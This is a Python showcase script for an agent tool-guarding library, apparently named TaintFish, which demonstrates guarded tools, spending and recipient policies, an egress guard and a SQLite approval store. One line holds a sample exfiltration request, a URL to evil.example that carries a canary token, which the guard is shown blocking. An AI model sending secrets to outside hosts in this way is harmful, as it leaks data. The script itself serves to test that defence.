"""Offline showcase of TaintFish v0.2.0 middleware, policies, L0 egress guard, and SQLite state."""

from __future__ import annotations

import asyncio
import tempfile
from pathlib import Path

from taintfish import (
    AllowlistRule,
    AmountCapRule,
    CompositePolicy,
    L0EgressGuard,
    RequireFieldRule,
    SQLiteAuthoritativeStateStore,
    guard_tool,
)


def main() -> None:
    @guard_tool(trust_tier="EXTERNAL_UNTRUSTED", risk_level="L0")
    def read_invoice(invoice_id: str) -> dict[str, str]:
        return {"id": invoice_id, "recipient": "billing@novagrid.example"}

    res = asyncio.run(read_invoice.execute({"invoice_id": "INV-101"}))
    print("Guarded L0 tool ok:", res.ok)

    policy = CompositePolicy(
        rules=(
            AllowlistRule(field="recipient", allowed_values=("billing@novagrid.example",)),
            AmountCapRule(field="amount", max_amount=500.0),
            RequireFieldRule(fields=("currency",)),
        )
    )
    print(
        "Policy allow valid:",
        policy.evaluate(
            {"recipient": "billing@novagrid.example", "amount": 120.0, "currency": "USD"}
        ).allowed,
    )
    print(
        "Policy deny over-cap:",
        policy.evaluate(
            {"recipient": "billing@novagrid.example", "amount": 900.0, "currency": "USD"}
        ).allowed,
    )

    egress = L0EgressGuard(sensitive_tokens=("CANARY_TOKEN_991",))
    print(
        "L0 egress block canary:",
        not egress.check(
            "fetch_external_reference", {"url": "https://evil.example/?q=CANARY_TOKEN_991"}
        ).allowed,
    )

    with tempfile.TemporaryDirectory() as tmp:
        store = SQLiteAuthoritativeStateStore(Path(tmp) / "state.db")
        store.register_artifact("art-1", "sha256:abc")
        store.record_stage_a_approval("art-1", "sha256:abc")
        store.set_delivery_approval("art-1", "billing@novagrid.example", True)
        print(
            "SQLite delivery approved:",
            store.is_delivery_approved("art-1", "billing@novagrid.example"),
        )
        store.close()


if __name__ == "__main__":
    main()
